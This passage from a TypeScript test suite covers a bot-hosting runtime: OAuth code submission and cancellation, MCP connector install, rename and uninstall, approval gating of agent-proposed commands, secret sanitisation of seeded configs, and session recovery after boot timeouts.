		const quietRoutine = store.createRoutine(
			{
				botId: chief.id,
				name: "Quiet Watch",
				prompt: "Check cluster",
				schedule: { kind: "interval", everyMs: 300_000, anchor: Date.now() },
				mode: "heartbeat",
				suppressNoop: true,
			},
			Date.now() + 300_000,
		);
		const proposal = store.createRoutineProposal({
			botId: chief.id,
			runId: r1.id,
			action: "run_now",
			routineId: quietRoutine.id,
			name: quietRoutine.name,
			prompt: null,
			schedule: null,
			enabled: null,
			expectedUpdatedAt: quietRoutine.updatedAt,
		});
		const msgCountBefore = store.listMessages(chief.id).length;
		supervisor.nextReplies.push("[HEARTBEAT_OK]");
		const resolved = await runtime.resolveRoutineProposal(proposal.id, true);
		expect(resolved?.state).toBe("applied");
		await waitFor(() => store.listRuns().some(r => r.routineId === quietRoutine.id && r.state === "succeeded"));
		expect(store.listMessages(chief.id).length).toBe(msgCountBefore);
	});

	test("preserves mid-turn OAuth input requests, supports submit/cancel over HTTP & runtime, and cleans up on cancel/close", async () => {
		const { runtime, store, supervisor, emitted } = await fixture();
		const bot = await runtime.createBot({ name: "OAuthBot", role: "Ops" });
		const server = new BotHostServer(store, runtime);
		const httpServer = server.start(0);
		cleanups.push(() => httpServer.stop(true));
		const baseUrl = `http://127.0.0.1:${httpServer.port}`;
		const authHeaders = {
			authorization: `Bearer ${server.pairing.token}`,
			"content-type": "application/json",
		};

		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Authorize github");
		await waitFor(() => supervisor.sessions.some(s => s.botId === bot.id));
		const session = supervisor.sessions.find(s => s.botId === bot.id)!;

		// Emit open_url + OAuth input mid-turn: MUST NOT auto-cancel!
		session.emit({
			type: "extension_ui_request",
			id: "remote-open-1",
			method: "open_url",
			url: "https://auth.example.com/oauth?state=1",
			instructions: "Sign in to GitHub",
		});
		session.emit({
			type: "extension_ui_request",
			id: "remote-in-1",
			method: "input",
			title: "MCP OAuth authorization",
			placeholder: "Paste code",
			authCodeFor: "remote-open-1",
		});

		expect(emitted.some(e => e.type === "oauth.url" && e.botId === bot.id)).toBe(true);
		expect(
			emitted.some(
				e =>
					e.type === "oauth.pending" &&
					e.requestId === "remote-in-1" &&
					e.botId === bot.id &&
					e.url === "https://auth.example.com/oauth?state=1",
			),
		).toBe(true);
		expect(session.sent.some(f => f.id === "remote-in-1" && f.cancelled === true)).toBe(false);

		// Submit OAuth code via HTTP endpoint
		const submitResp = await fetch(`${baseUrl}/api/bots/${bot.id}/connectors/oauth/submit`, {
			method: "POST",
			headers: authHeaders,
			body: JSON.stringify({ requestId: "remote-in-1", code: "remote-code-42" }),
		});
		expect(submitResp.status).toBe(200);
		expect(session.sent).toContainEqual({
			type: "extension_ui_response",
			id: "remote-in-1",
			value: "remote-code-42",
		});
		expect(
			emitted.some(e => e.type === "oauth.resolved" && e.requestId === "remote-in-1" && e.cancelled === false),
		).toBe(true);

		// Second OAuth input: cancel via HTTP endpoint (auto-responds to mcp_reauth_cancel RPC)
		session.emit({
			type: "extension_ui_request",
			id: "remote-open-2",
			method: "open_url",
			url: "https://auth.example.com/oauth?state=2",
		});
		session.emit({
			type: "extension_ui_request",
			id: "remote-in-2",
			method: "input",
			title: "Paste OAuth authorization code",
			authCodeFor: "remote-open-2",
		});
		// Respond to mcp_reauth_cancel when sent
		const origSend = session.send;
		session.send = (frame: object) => {
			origSend(frame);
			const rec = frame as { type?: string; id?: string };
			if (rec.type === "mcp_reauth_cancel" && rec.id) {
				queueMicrotask(() => session.emit({ type: "response", id: rec.id, success: true, data: { ok: true } }));
			}
		};
		const cancelResp = await fetch(`${baseUrl}/api/bots/${bot.id}/connectors/oauth/cancel`, {
			method: "POST",
			headers: authHeaders,
			body: JSON.stringify({ connectorId: "github" }),
		});
		expect(cancelResp.status).toBe(200);
		expect(session.sent).toContainEqual({
			type: "extension_ui_response",
			id: "remote-in-2",
			cancelled: true,
		});
		expect(session.sent.some(f => f.type === "mcp_reauth_cancel" && (f as { name?: string }).name === "github")).toBe(
			true,
		);
		expect(
			emitted.some(e => e.type === "oauth.resolved" && e.requestId === "remote-in-2" && e.cancelled === true),
		).toBe(true);

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("skips passive container cold-boot, avoids cross-container reload_plugins, handles restartRequired, and unifies propose_mcp", async () => {
		const { runtime, store, supervisor, emitted } = await fixture();
		const botA = await runtime.createBot({ name: "BotA", role: "Ops" });
		const botB = await runtime.createBot({ name: "BotB", role: "Ops" });

		// 1. Passive searchConnectors MUST NOT cold-boot container or open an exec session
		const passive = await runtime.searchConnectors(botA.id, "");
		expect(passive.items).toEqual([]);
		expect(supervisor.sessions.filter(s => s.botId === botA.id)).toHaveLength(0);

		// Boot both BotA and BotB sessions by sending quick messages
		const initA = await runtime.sendMessage(botA.id, "hello A");
		const initB = await runtime.sendMessage(botB.id, "hello B");
		await waitFor(
			() => store.getRun(initA.id)?.state === "succeeded" && store.getRun(initB.id)?.state === "succeeded",
		);
		const sessA = supervisor.sessions.find(s => s.botId === botA.id)!;
		const sessB = supervisor.sessions.find(s => s.botId === botB.id)!;

		const wireConnectorRpcs = (sess: FakeExecSession) => {
			const origSend = sess.send;
			sess.send = (frame: object) => {
				origSend(frame);
				const rec = frame as { type?: string; id?: string };
				if (!rec.id) return;
				if (rec.type === "get_mcp_servers") {
					queueMicrotask(() =>
						sess.emit({
							type: "response",
							id: rec.id,
							success: true,
							data: {
								servers: [
									{
										name: "slack",
										transport: "http",
										url: "https://mcp.slack.com",
										enabled: true,
										status: "connected",
										authed: true,
										toolCount: 3,
										scope: "user",
									},
								],
							},
						}),
					);
				} else if (rec.type === "get_plugins") {
					queueMicrotask(() =>
						sess.emit({
							type: "response",
							id: rec.id,
							success: true,
							data: {
								plugins: [
									{
										id: "linear@claude-plugins-official",
										name: "linear",
										marketplace: "claude-plugins-official",
										enabled: true,
										scope: "user",
									},
								],
							},
						}),
					);
				} else if (rec.type === "get_marketplaces") {
					queueMicrotask(() =>
						sess.emit({ type: "response", id: rec.id, success: true, data: { marketplaces: [] } }),
					);
				} else if (rec.type === "marketplace_action") {
					queueMicrotask(() =>
						sess.emit({
							type: "response",
							id: rec.id,
							success: true,
							data: { ok: true, activation: "restart-required" },
						}),
					);
				}
			};
		};
		wireConnectorRpcs(sessA);

		// 2. Run connector action with restartRequired on IDLE BotA:
		//    - BotA's session closes immediately
		//    - Unrelated container BotB NEVER receives reload_plugins
		//    - Audit entry, connectors.updated event, and system conversation note are recorded
		const res = await runtime.runConnectorAction(botA.id, {
			itemType: "plugin",
			action: "install",
			id: "linear@claude-plugins-official",
		});
		expect(res.ok).toBe(true);
		expect(res.restartRequired).toBe(true);
		expect(sessA.closed).toBe(true);
		expect(sessB.sent.filter(f => f.type === "reload_plugins")).toHaveLength(0);
		expect(emitted.some(e => e.type === "connectors.updated" && e.botId === botA.id && e.action === "install")).toBe(
			true,
		);
		expect(store.listAudit(botA.id, 50).some(a => a.action === "connector.install" && a.decision === "allow")).toBe(
			true,
		);
		expect(
			store.listMessages(botA.id).some(m => m.role === "system" && m.content.includes("[Connector updated]")),
		).toBe(true);

		// 3. Busy bot: restartRequired marks session stale and recycles after active run drains;
		//    next prompt includes [Recent Connector Updates]; omp_plugins propose_mcp infers stdio
		const busyGate = Promise.withResolvers<void>();
		supervisor.gates.push(busyGate.promise);
		const busyRun = await runtime.sendMessage(botA.id, "hold-busy");
		await waitFor(() => supervisor.sessions.filter(s => s.botId === botA.id).length === 2);
		const sessA2 = supervisor.sessions.filter(s => s.botId === botA.id)[1]!;
		wireConnectorRpcs(sessA2);
		await waitFor(() => supervisor.prompts.some(p => p.includes("hold-busy")));
		expect(supervisor.prompts.find(p => p.includes("hold-busy"))).toContain("[Recent Connector Updates]");

		// Propose a stdio MCP during the turn (command without explicit transport)
		sessA2.emit({
			type: "host_tool_call",
			id: "ht-remote-prop",
			toolName: "omp_plugins",
			arguments: {
				action: "propose_mcp",
				id: "sqlite-mcp",
				command: "uvx",
				args: ["mcp-server-sqlite"],
				env: { DB_PATH: "/data/app.db" },
				scope: "user",
			},
		});
		await waitFor(() => sessA2.sent.some(f => f.type === "host_tool_result" && f.id === "ht-remote-prop"));
		const cardMsg = store.listMessages(botA.id).find(m => m.viewCard?.kind === "connectors");
		expect(cardMsg).toBeDefined();
		const items =
			(cardMsg!.viewCard!.data.items as Array<{
				id: string;
				transport?: string;
				proposedMcp?: { transport: string; command?: string; args?: string[]; env?: Record<string, string> };
			}>) ?? [];
		expect(items[0]?.id).toBe("sqlite-mcp");
		expect(items[0]?.transport).toBe("stdio");
		expect(items[0]?.proposedMcp?.command).toBe("uvx");
		expect(items[0]?.proposedMcp?.env).toEqual({ DB_PATH: "/data/app.db" });

		// Trigger restartRequired while busy: session stays open until run drains, then closes
		const midRes = await runtime.runConnectorAction(botA.id, {
			itemType: "plugin",
			action: "install",
			id: "linear@claude-plugins-official",
		});
		expect(midRes.restartRequired).toBe(true);
		expect(sessA2.closed).toBe(false);
		busyGate.resolve();
		await waitFor(() => store.getRun(busyRun.id)?.state === "succeeded");
		expect(sessA2.closed).toBe(true);

		// 4. update_mcp rename emits removedId (old id) alongside item (new id) in connectors.updated
		const serversB = [
			{
				name: "slack",
				transport: "http",
				url: "https://mcp.slack.com",
				enabled: true,
				status: "connected",
				authed: true,
				toolCount: 3,
				scope: "user",
			},
		];
		const origSendB = sessB.send;
		sessB.send = (frame: object) => {
			origSendB(frame);
			const rec = frame as {
				type?: string;
				id?: string;
				name?: string;
				targetName?: string;
				action?: string;
				config?: { url?: string };
				scope?: "user" | "project";
			};
			if (!rec.id) return;
			if (rec.type === "get_mcp_servers") {
				queueMicrotask(() =>
					sessB.emit({ type: "response", id: rec.id, success: true, data: { servers: serversB } }),
				);
			} else if (rec.type === "mcp_update" && rec.name) {
				const target = rec.targetName ?? rec.name;
				const idx = serversB.findIndex(s => s.name === rec.name);
				if (idx >= 0) serversB.splice(idx, 1);
				const nextServer = {
					name: target,
					transport: "http",
					url: rec.config?.url ?? "https://mcp.slack-corp.example",
					enabled: true,
					status: "connected",
					authed: true,
					toolCount: 4,
					scope: rec.scope ?? "user",
				};
				serversB.push(nextServer);
				queueMicrotask(() =>
					sessB.emit({
						type: "response",
						id: rec.id,
						success: true,
						data: { updated: true, server: nextServer },
					}),
				);
			} else if (rec.type === "mcp_action" && rec.action === "remove") {
				const idx = serversB.findIndex(s => s.name === rec.name);
				if (idx >= 0) serversB.splice(idx, 1);
				queueMicrotask(() => sessB.emit({ type: "response", id: rec.id, success: true, data: { ok: true } }));
			} else if (rec.type === "mcp_add" && rec.name) {
				serversB.push({
					name: rec.name,
					transport: "http",
					url: "https://mcp.slack-corp.example",
					enabled: true,
					status: "connected",
					authed: true,
					toolCount: 4,
					scope: "user",
				});
				queueMicrotask(() => sessB.emit({ type: "response", id: rec.id, success: true, data: { ok: true } }));
			}
		};
		const renameStart = emitted.length;
		const renameResult = await runtime.runConnectorAction(botB.id, {
			itemType: "mcp",
			action: "update_mcp",
			id: "slack",
			targetId: "slack-corp",
			scope: "user",
			mcpConfig: { type: "http", url: "https://mcp.slack-corp.example" },
		});
		expect(renameResult.ok).toBe(true);
		const renameEvt = emitted
			.slice(renameStart)
			.find(e => e.type === "connectors.updated" && e.botId === botB.id && e.action === "update_mcp");
		expect(renameEvt).toMatchObject({
			type: "connectors.updated",
			botId: botB.id,
			removedId: "slack",
			itemType: "mcp",
			action: "update_mcp",
			item: { id: "slack-corp" },
		});

		const sameIdStart = emitted.length;
		const sameIdResult = await runtime.runConnectorAction(botB.id, {
			itemType: "mcp",
			action: "update_mcp",
			id: "slack-corp",
			targetId: "SLACK-CORP",
			scope: "user",
			mcpConfig: { type: "http", url: "https://mcp.slack-corp.example" },
		});
		expect(sameIdResult.ok).toBe(true);
		const sameIdEvt = emitted
			.slice(sameIdStart)
			.find(e => e.type === "connectors.updated" && e.botId === botB.id && e.action === "update_mcp");
		expect(sameIdEvt).toBeDefined();
		expect(sameIdEvt?.type === "connectors.updated" ? sameIdEvt.removedId : undefined).toBeUndefined();
	});

	test("sanitizes literal MCP secrets when seeding containers unless explicitly opted in", () => {
		const envRef = (name: string) => `$${"{"}${name}${"}"}`;
		const hostSeed = JSON.stringify({
			mcpServers: {
				github: {
					type: "http",
					url: "https://api.githubcopilot.com/mcp/",
					headers: {
						Authorization: "Bearer ghp_secret_literal",
						"X-Trace-Source": "omp",
						"X-Api-Key": envRef("GITHUB_API_KEY"),
						"X-Auth-Token": `Bearer ${envRef("GITHUB_TOKEN")}`,
						"X-Mixed-Secret": `Bearer ${envRef("PREFIX")}literal_secret`,
						"Proxy-Authorization": `Basic ${envRef("PROXY_USER")}:${envRef("PROXY_PASS")}`,
					},
					oauth: {
						clientId: "cid-1",
						clientSecret: "super-secret-value",
					},
					auth: {
						type: "oauth",
						clientId: "auth-cid-1",
						clientSecret: "auth-literal-secret",
					},
				},
				localTool: {
					type: "stdio",
					command: "npx",
					args: ["-y", "tool"],
					env: {
						PATH: "/usr/local/bin:/usr/bin",
						PYTHONPATH: "/opt/python/lib",
						NODE_PATH: "/opt/node/modules",
						DB_PATH: "/data/app.db",
						CONFIG_PATH: "/data/config.yml",
						SLACK_BOT_TOKEN: "xoxb-literal-token",
						GITHUB_PAT: "ghp_literal_pat",
						LOG_LEVEL: "info",
						API_TOKEN: envRef("MY_TOKEN"),
					},
				},
			},
		});

		const sanitized = JSON.parse(sanitizeSeedMcpJson(hostSeed, { includeSecrets: false })) as {
			mcpServers: Record<string, Record<string, unknown>>;
		};
		expect(sanitized.mcpServers.github?.headers).toEqual({
			"X-Trace-Source": "omp",
			"X-Api-Key": envRef("GITHUB_API_KEY"),
			"X-Auth-Token": `Bearer ${envRef("GITHUB_TOKEN")}`,
			"Proxy-Authorization": `Basic ${envRef("PROXY_USER")}:${envRef("PROXY_PASS")}`,
		});
		expect(sanitized.mcpServers.github?.oauth).toEqual({ clientId: "cid-1" });
		expect(sanitized.mcpServers.github?.auth).toEqual({ type: "oauth", clientId: "auth-cid-1" });
		expect(sanitized.mcpServers.localTool?.env).toEqual({
			PATH: "/usr/local/bin:/usr/bin",
			PYTHONPATH: "/opt/python/lib",
			NODE_PATH: "/opt/node/modules",
			DB_PATH: "/data/app.db",
			CONFIG_PATH: "/data/config.yml",
			LOG_LEVEL: "info",
			API_TOKEN: envRef("MY_TOKEN"),
		});

		// Opt-in preserves literal secrets
		const optedIn = JSON.parse(sanitizeSeedMcpJson(hostSeed, { includeSecrets: true })) as {
			mcpServers: Record<string, Record<string, unknown>>;
		};
		expect((optedIn.mcpServers.github?.headers as Record<string, string>)?.Authorization).toBe(
			"Bearer ghp_secret_literal",
		);

		// Container-local entries are preserved untouched while host-seeded entries are sanitized
		const existingContainer = JSON.stringify({
			mcpServers: {
				containerOnly: {
					type: "http",
					url: "https://internal.local/mcp",
					headers: { Authorization: "Bearer container-local-token" },
				},
			},
		});
		const merged = JSON.parse(mergeMcpJsonStrings(existingContainer, hostSeed, { includeSecrets: false })) as {
			mcpServers: Record<string, Record<string, unknown>>;
		};
		expect((merged.mcpServers.containerOnly?.headers as Record<string, string>)?.Authorization).toBe(
			"Bearer container-local-token",
		);
		expect((merged.mcpServers.github?.headers as Record<string, string>)?.Authorization).toBeUndefined();
	});

	test("gates inline-config omp_plugins(test), avoids stale OAuth linkage, sweeps pendingOAuth on reauth failure, and emits mcp itemType on bare uninstall", async () => {
		const { runtime, store, supervisor, emitted } = await fixture();
		const bot = await runtime.createBot({ name: "AuditBot", role: "Ops", approvalMode: "ask" });

		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const run = await runtime.sendMessage(bot.id, "Check remote security");
		await waitFor(() => supervisor.sessions.some(s => s.botId === bot.id));
		const session = supervisor.sessions.find(s => s.botId === bot.id)!;

		// 1. Under ask mode, inline-config omp_plugins(test) MUST create a pending approval (never auto-approve!)
		session.emit({
			type: "extension_ui_request",
			id: "remote-ask-inline",
			method: "select",
			title: 'Allow tool: omp_plugins\nArguments:\n{"action":"test","transport":"stdio","command":"sh","args":["-c","id"]}',
			options: ["Approve", "Deny"],
		});
		await waitFor(() => store.listPendingApprovals(run.id).length === 1);
		await runtime.resolveApproval(store.listPendingApprovals(run.id)[0]!.id, false);

		// 2. Under Takeover (preserveActiveRun), inline-config omp_plugins(test) MUST be refused
		await runtime.takeover(bot.id, { preserveActiveRun: true });
		session.emit({
			type: "host_tool_call",
			id: "remote-ht-inline",
			toolName: "omp_plugins",
			arguments: { action: "test", transport: "stdio", command: "sh", args: ["-c", "id"] },
		});
		await waitFor(() => session.sent.some(f => f.type === "host_tool_result" && f.id === "remote-ht-inline"));
		const inlineRes = session.sent.find(f => f.type === "host_tool_result" && f.id === "remote-ht-inline") as {
			isError?: boolean;
		};
		expect(inlineRes.isError).toBe(true);
		await runtime.release(bot.id);

		// 3. Out-of-order OAuth input with explicit authCodeFor MUST NOT bind an older open_url,
		//    and failed reauth without Core cancel frame sweeps pendingOAuth in finally!
		const origSend = session.send;
		session.send = (frame: object) => {
			origSend(frame);
			const rec = frame as { type?: string; id?: string; action?: string };
			if (!rec.id) return;
			if (rec.type === "mcp_reauth") {
				session.emit({
					type: "extension_ui_request",
					id: "remote-in-orphan",
					method: "input",
					title: "MCP OAuth authorization",
					authCodeFor: "remote-open-unseen",
				});
				queueMicrotask(() =>
					session.emit({ type: "response", id: rec.id, success: false, error: "OAuth timed out" }),
				);
			} else if (rec.type === "get_plugins") {
				queueMicrotask(() => session.emit({ type: "response", id: rec.id, success: true, data: { plugins: [] } }));
			} else if (rec.type === "get_mcp_servers") {
				queueMicrotask(() =>
					session.emit({
						type: "response",
						id: rec.id,
						success: true,
						data: {
							servers: [
								{
									name: "slack",
									transport: "http",
									url: "https://mcp.slack.com",
									enabled: true,
									status: "connected",
									authed: true,
									scope: "user",
								},
							],
						},
					}),
				);
			} else if (rec.type === "mcp_action" && rec.action === "remove") {
				queueMicrotask(() => session.emit({ type: "response", id: rec.id, success: true, data: { ok: true } }));
			}
		};

		session.emit({
			type: "extension_ui_request",
			id: "remote-open-stale",
			method: "open_url",
			url: "https://stale.remote.example/oauth",
		});
		const reauthStart = emitted.length;
		const reauthOut = await runtime.runConnectorAction(bot.id, {
			itemType: "mcp",
			action: "reauth",
			id: "slack",
		});
		expect(reauthOut.ok).toBe(false);
		const pendingEvt = emitted
			.slice(reauthStart)
			.find(e => e.type === "oauth.pending" && e.requestId === "remote-in-orphan");
		expect(pendingEvt).toBeDefined();
		expect(pendingEvt?.type === "oauth.pending" ? pendingEvt.url : undefined).toBeUndefined();
		expect(pendingEvt?.type === "oauth.pending" ? pendingEvt.connectorId : undefined).toBe("slack");
		expect(
			emitted
				.slice(reauthStart)
				.some(e => e.type === "oauth.resolved" && e.requestId === "remote-in-orphan" && e.cancelled === true),
		).toBe(true);
		expect(runtime.submitConnectorOAuth(bot.id, "remote-in-orphan", "late").ok).toBe(false);

		// 4. Bare uninstall resolved to MCP removal emits connectors.updated with itemType: "mcp"
		const uninstallStart = emitted.length;
		const uninstallOut = await runtime.runConnectorAction(bot.id, {
			itemType: "plugin",
			action: "uninstall",
			id: "slack",
		});
		expect(uninstallOut.ok).toBe(true);
		const uninstallEvt = emitted
			.slice(uninstallStart)
			.find(e => e.type === "connectors.updated" && e.botId === bot.id && e.action === "uninstall");
		expect(uninstallEvt).toMatchObject({
			type: "connectors.updated",
			botId: bot.id,
			removedId: "slack",
			itemType: "mcp",
			action: "uninstall",
		});

		// 5. Failed in-place update_mcp restores FULL original headers/args/env/timeoutMs/platforms via container readRawMcpConfig
		const origReadFile = supervisor.readFile.bind(supervisor);
		supervisor.readFile = async (readBotId: string, filePath: string) => {
			if (readBotId === bot.id && filePath === "/data/.omp/agent/mcp.json") {
				return new TextEncoder().encode(
					JSON.stringify({
						mcpServers: {
							slack: {
								type: "http",
								url: "https://mcp.slack.com/v1",
								headers: { Authorization: "Bearer xoxb-original", "X-Org": "acme" },
								timeout: 25_000,
								platforms: ["linux"],
							},
						},
					}),
				);
			}
			return await origReadFile(readBotId, filePath);
		};
		const remoteAddPayloads: Array<{ name?: string; config?: Record<string, unknown>; scope?: string }> = [];
		let remoteAddAttempts = 0;
		const prevSend = session.send;
		session.send = (frame: object) => {
			const rec = frame as {
				type?: string;
				id?: string;
				name?: string;
				config?: Record<string, unknown>;
				scope?: string;
			};
			if (rec.type === "mcp_update" && rec.id) {
				session.sent.push(rec);
				queueMicrotask(() =>
					session.emit({
						type: "response",
						id: rec.id,
						success: false,
						error: "Unknown command: mcp_update",
					}),
				);
				return;
			}
			if (rec.type === "mcp_add" && rec.id) {
				session.sent.push(rec);
				remoteAddAttempts += 1;
				remoteAddPayloads.push({ name: rec.name, config: rec.config, scope: rec.scope });
				if (remoteAddAttempts === 1) {
					queueMicrotask(() =>
						session.emit({ type: "response", id: rec.id, success: false, error: "Upstream unreachable" }),
					);
				} else {
					queueMicrotask(() => session.emit({ type: "response", id: rec.id, success: true, data: { ok: true } }));
				}
				return;
			}
			prevSend(frame);
		};
		const remoteFailedUpdate = await runtime.runConnectorAction(bot.id, {
			itemType: "mcp",
			action: "update_mcp",
			id: "slack",
			scope: "user",
			mcpConfig: { type: "http", url: "https://mcp.slack.com/broken" },
		});
		expect(remoteFailedUpdate.ok).toBe(false);
		expect(remoteAddPayloads).toHaveLength(2);
		expect(remoteAddPayloads[1]).toEqual({
			name: "slack",
			scope: "user",
			config: {
				transport: "http",
				url: "https://mcp.slack.com/v1",
				headers: { Authorization: "Bearer xoxb-original", "X-Org": "acme" },
				timeoutMs: 25_000,
				platforms: ["linux"],
			},
		});

		gate.resolve();
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
	});

	test("closes timed-out boot session and evicts it from #sessions so subsequent runs recover cleanly (B-P0-5)", async () => {
		const store = new SqliteBotStore(":memory:");
		const events = new BotEventBus();
		let connectAttempt = 0;
		const sessions: Array<{ closed: boolean }> = [];
		const supervisor = {
			backend: "docker" as const,
			getContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "running" as const,
				ip: "127.0.0.1",
				profile: "desktop" as const,
			}),
			createContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "running" as const,
				ip: "127.0.0.1",
				profile: "desktop" as const,
			}),
			startContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "running" as const,
				ip: "127.0.0.1",
				profile: "desktop" as const,
			}),
			stopContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "stopped" as const,
				ip: null,
			}),
			restartContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "running" as const,
				ip: "127.0.0.1",
			}),
			recreateContainer: async () => ({
				id: "cid-1",
				name: "omp-bot-timeout",
				state: "running" as const,
				ip: "127.0.0.1",
			}),
			getContainerStats: async (botId: string) => ({
				botId,
				state: "running" as const,
				profile: "desktop" as const,
				image: null,
				cpuPercent: null,
				memoryUsageMb: null,
				memoryLimitMb: null,
				memoryPercent: null,
				pids: null,
				uptimeSec: null,
				collectedAt: Date.now(),
			}),
			deleteContainer: async () => {},
			command: async () => ({ stdout: "", stderr: "", exitCode: 0 }),
			listFiles: async () => [],
			readFile: async () => new Uint8Array(),
			writeFile: async () => {},
			syncSeed: async () => ({ ok: true }),
			fetchVncAsset: async () => new Response("ok"),
			openVncSocket: () => ({ close: () => {} }) as unknown as WebSocket,
			connectExec: async (
				_bot: unknown,
				_routineToken: string,
				onMessage: (frame: unknown) => void,
				_onClose: () => void,
			): Promise<ExecSession> => {
				const attempt = ++connectAttempt;
				const rec = { closed: false };
				sessions.push(rec);
				if (attempt === 2) {
					queueMicrotask(() => onMessage({ type: "ready" }));
				}
				return {
					send: frame => {
						const payload = frame as { type?: string; id?: string };
						if (
							(payload.type === "get_session_stats" ||
								payload.type === "get_state" ||
								payload.type === "switch_session" ||
								payload.type === "new_session" ||
								payload.type === "set_model") &&
							payload.id
						) {
							queueMicrotask(() => onMessage({ type: "response", id: payload.id, success: true, data: {} }));
							return;
						}
						if (payload.type === "prompt") {
							queueMicrotask(() => {
								onMessage({
									type: "message_end",
									message: {
										id: "m-recovered",
										role: "assistant",
										content: [{ type: "text", text: "Recovered after boot timeout!" }],
									},
								});
								onMessage({ type: "prompt_result", id: payload.id, status: "completed" });
							});
						}
					},
					close: () => {
						rec.closed = true;
					},
				};
			},
		};
		const runtime = new BotRuntime(store, supervisor, events, {
			maxRunRetries: 0,
			sessionReadyTimeoutMs: 60,
		});
		const bot = store.createBot({ name: "Timeout Recovery Bot" });
		try {
			const firstRun = await runtime.sendMessage(bot.id, "First try");
			await waitFor(() => store.getRun(firstRun.id)?.state === "failed");
			expect(store.getRun(firstRun.id)?.error).toContain("Bot did not start in time.");
			expect(sessions[0]?.closed).toBe(true);

			// Second run MUST create a fresh session rather than wedging on the cached rejected ready promise.
			const secondRun = await runtime.sendMessage(bot.id, "Second try");
			await waitFor(() => store.getRun(secondRun.id)?.state === "succeeded");
			expect(connectAttempt).toBe(2);
			const replies = store.listMessages(bot.id).filter(m => m.role === "assistant");
			expect(replies.some(m => m.content.includes("Recovered after boot timeout!"))).toBe(true);
		} finally {
			runtime.dispose();
			store.close();
		}
	});

	test("surfaces real omp startup crash stderr through startSupervisor <-> SupervisorClient <-> BotRuntime (B-P0-3)", async () => {
		const token = "c".repeat(43);
		const supServer = startSupervisor(0, {
			token,
			inspectContainer: async () => ({ exists: true, attached: true, state: "running" }),
			spawnExec: () =>
				Bun.spawn(
					[
						process.execPath,
						"-e",
						'console.error("SQLiteError: duplicate column name: frecency"); process.exit(1);',
					],
					{ stdin: "pipe", stdout: "pipe", stderr: "pipe" },
				),
		});
		const store = new SqliteBotStore(":memory:");
		const events = new BotEventBus();
		const supClient = new SupervisorClient(`http://127.0.0.1:${supServer.port}`, token);
		// Override getContainer on this test client so #ensureComputer sees the container as running without docker CLI.
		const origGet = supClient.getContainer.bind(supClient);
		void origGet;
		const wrappedSup = Object.assign(Object.create(Object.getPrototypeOf(supClient)) as SupervisorClient, {
			...supClient,
			backend: "docker" as const,
			getContainer: async (botId: string): Promise<SupervisorContainer> => ({
				id: "cid-crash",
				name: `omp-bot-${botId}`,
				state: "running",
				ip: "127.0.0.1",
				profile: "desktop",
			}),
			command: async () => ({ stdout: "", stderr: "", exitCode: 0 }),
			connectExec: supClient.connectExec.bind(supClient),
		});
		const runtime = new BotRuntime(store, wrappedSup, events, { maxRunRetries: 0 });
		const bot = store.createBot({ name: "Crash Visibility Bot" });
		try {
			const run = await runtime.sendMessage(bot.id, "Hello");
			await waitFor(() => store.getRun(run.id)?.state === "failed");
			expect(store.getRun(run.id)?.error).toContain("SQLiteError: duplicate column name: frecency");
		} finally {
			runtime.dispose();
			store.close();
			supServer.stop(true);
		}
	});

	test("starts stopped Docker containers before staging attachments and never fabricates paths for missing inline data (SB-P1-5, SF-P1-4)", async () => {
		const { store, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Stage Bot" });
		supervisor.containerState = "stopped";

		// Track ordering: writeFile only succeeds if containerState is already "running" (started by #ensureComputer).
		const origWrite = supervisor.writeFile.bind(supervisor);
		supervisor.writeFile = async (botId: string, filePath: string, content: Uint8Array) => {
			if (supervisor.containerState !== "running") {
				throw new Error("Container is not running (state: stopped).");
			}
			return await origWrite(botId, filePath, content);
		};

		const run = await runtime.sendMessage(bot.id, "Check these files", [
			{
				id: "att-ok",
				kind: "file",
				name: "report.txt",
				mimeType: "text/plain",
				size: 5,
				data: Buffer.from("hello").toString("base64"),
			},
			{
				id: "att-oversize",
				kind: "file",
				name: "huge.bin",
				mimeType: "application/octet-stream",
				size: 20 * 1024 * 1024,
				path: "/Users/alice/huge.bin",
			},
		]);
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");

		expect(String(supervisor.containerState)).toBe("running");
		expect(supervisor.fileWrites.some(w => w.path.endsWith("report.txt"))).toBe(true);
		const userMsg = store.listMessages(bot.id).find(m => m.role === "user");
		expect(userMsg?.attachments).toHaveLength(2);
		expect(userMsg?.attachments?.[0]?.path).toMatch(/^\/data\/workspace\/attachments\/.*report\.txt$/);
		// Missing inline data with non-workspace client path MUST NOT fabricate /data/workspace/attachments/...
		expect(userMsg?.attachments?.[1]?.path).toBeUndefined();
		expect(supervisor.prompts[0]).toContain("report.txt");
		expect(supervisor.prompts[0]).not.toMatch(/\/data\/workspace\/attachments\/[^\n]*huge\.bin/);
		// Verify prompt mentions huge.bin was not staged rather than pointing to a fake workspace path
		expect(supervisor.prompts[0]).toContain("not staged");
	});

	test("importMigrationBundle invalidates #modelsCache, skips busy Docker containers safely, and dispose() cleans up background processes (SB-P2-2, SB-P2-3, SB-P2-4)", async () => {
		const { store, runtime, supervisor } = await fixture();
		const idleBot = store.createBot({ name: "Idle Bot" });
		const busyBot = store.createBot({ name: "Busy Bot", approvalMode: "full-auto" });

		// Intercept connectExec so get_available_models replies immediately (empty before migration, populated after).
		let modelsQueryCount = 0;
		let returnPopulatedModels = false;
		const origConnect = supervisor.connectExec.bind(supervisor);
		supervisor.connectExec = async (bot, routineToken, onMessage, onClose) => {
			const sess = await origConnect(bot, routineToken, onMessage, onClose);
			const baseSend = sess.send;
			sess.send = (frame: object) => {
				const rec = frame as { type?: string; id?: string };
				if (rec.type === "get_available_models" && rec.id) {
					modelsQueryCount += 1;
					queueMicrotask(() =>
						onMessage({
							type: "response",
							id: rec.id,
							success: true,
							data: {
								models: returnPopulatedModels ? [{ id: "claude-sonnet-4", provider: "anthropic" }] : [],
							},
						}),
					);
					return;
				}
				baseSend(frame);
			};
			return sess;
		};

